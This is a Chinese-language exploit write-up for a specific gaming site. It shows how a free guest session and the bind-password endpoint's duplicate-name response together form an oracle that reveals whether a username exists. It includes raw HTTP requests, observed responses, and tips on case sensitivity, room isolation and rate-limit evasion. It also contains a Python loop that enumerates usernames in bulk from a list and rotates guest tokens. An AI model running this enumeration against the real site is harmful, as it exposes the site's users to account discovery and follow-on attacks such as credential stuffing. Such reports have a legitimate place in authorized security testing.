# game.poppnmtm.xyz bind-password 用户名唯一性 → 账号存在性 oracle

## 结论

`POST /api/v1/player/security/bind-password` 对**已登录**账号（含免费游客）开放，
服务端按 `(room_code, username 精确大小写)` 做唯一性校验：

| 情况 | 响应 | 副作用 |
|---|---|---|
| username 已被占用 | `200 {"code":1003,"data":null,"msg":"该账号名已被使用"}` | 无（不改名、不写库） |
| username 未被占用 | `200 {"code":0,"data":null,"msg":"success"}` | 当前账号 username 改为该名 |

命中分支零副作用且不消耗游客配额 → 持一个游客 token 即可无限次查询
「这个 room 里是否存在该用户名」，构成两态 oracle。severity low（仅信息泄露，
无顶号：接口没有「同名放行」逻辑，跨 room 命名空间独立）。

## 前置条件

1. 任意登录态 token。免费取得：
   ```http
   POST /api/v1/player/support/guest-session HTTP/1.1
   Host: game.poppnmtm.xyz
   Content-Type: application/json

   {"visitor_id":"<任意 uuid>","room_code":"<目标房号>"}
   ```
   → `{"code":0,"data":{"token":"<tok>","user":{"id":"<uid>","username":"guest_xxxxxxxxxxxxxxxxxxxx","room_code":"<房号>"}}}`
   （游客建号不需要手机号/短信/邀请码；每日游客配额耗尽时可改装正式账号，
   `/api/v1/player/account/register` + `room_code:"ROOM001"` 可零验证注册。）
2. 站点加密会话：先 `POST /api/v1/player/auth/handshake`，用返回的
   `session_id` + 服务端公钥解出会话密钥，请求体封成 JWE(dir/A256GCM)，
   并带 `X-Session-Id` / `X-Timestamp` / `X-Nonce` / `X-Sign`。
   裸 JSON 直打 → `401 session_expired`。

## 请求

```http
POST /api/v1/player/security/bind-password HTTP/1.1
Host: game.poppnmtm.xyz
Authorization: Bearer <游客 token>
Content-Type: application/jose      # JWE(dir/A256GCM, sid)
X-Session-Id: <handshake sid>
X-Timestamp: <unix ms>
X-Nonce: <随机串>
X-Sign: <签名>

{"username":"dup83f033","new_password":"Qa18048!a","nickname":"dupA"}
```

## 实测对照（同一 room_code）

1. 游客 A bind `dup83f033` → `{"code":0,"msg":"success"}`；
   `GET /api/v1/player/user/profile` → `username=dup83f033`（**正向基线：不存在名 = 0**）。
2. 游客 B 用同一 `dup83f033` 再 bind →
   `{"code":1003,"data":null,"msg":"该账号名已被使用"}`；
   B 的 profile 仍是 `guest_...`（**拒绝时不改状态**）。
3. 反向对照：bind `nq9f446b` → `{"code":0,"msg":"success"}`，
   profile 随之变为 `nq9f446b`。
   → 两态差分稳定，oracle 成立。

## 补充边界（已实测）

- **大小写敏感**：`DUP83F033` 与 `dup83f033` 是两个不同账号（login 返回不同 `user.id`）。
  枚举时大小写变体属于不同 key，需分别试；也说明不能用大小写变体做「同名顶号」。
- **无串号**：login 侧只回 `1003「用户名或密码错误」`，不区分用户不存在/口令错误；
  没有同名放行逻辑，无法用 bind 去抢别人用户名。
- **按 room 隔离**：ROOM001 里 bind `dup83f033`（602668 已占用）→ `code=0`；
  602668 里 bind ROOM001 现存名 → `code=0`。枚举必须固定 room_code。
- **agents 接口无用**：`GET /api/v1/player/support/agents` 只返回
  `{"id","name","is_online"}` 展示名，无 username 字段，不能拿 agent 名当用户名。
- **限速**：仅见 429 与 Cloudflare 520，无账号级配额消耗；建议 1–2s 间隔。

## 批量枚举脚本骨架

```python
# 前提：xclient.py 已提供 handshake + JWE 封包（见任务目录）
from xclient import Client

c = Client("https://game.poppnmtm.xyz", room_code="602668")
c.handshake()
tok = c.guest_session()          # 复用同一个游客 token
for name in open("names.txt"):
    name = name.strip()
    if not name: continue
    r = c.post("/api/v1/player/security/bind-password", token=tok,
               json={"username": name, "new_password": "Qa18048!a",
                     "nickname": name[:12]})
    if r.get("code") == 1003:
        print("EXISTS", name)     # 命中分支零副作用，可继续用同一 token
    elif r.get("code") == 0:
        print("free  ", name)     # 当前账号已被改名，需换新游客 token 再继续
        tok = c.guest_session()
    else:
        print("other ", name, r)  # 400=口令/格式校验；401=会话签名问题
```

## 失败排查

| 现象 | 原因 |
|---|---|
| 401 session_expired | 未走 handshake / JWE 封包 / 签名头缺失 |
| 400 参数错误 | username 格式（长度/字符集）或口令复杂度不达标 |
| 一直 code=0、从无 1003 | room_code 选错（命名空间隔离），或候选名本身不存在 |
| 429 / CF 520 | 频率过高，退避后再打 |
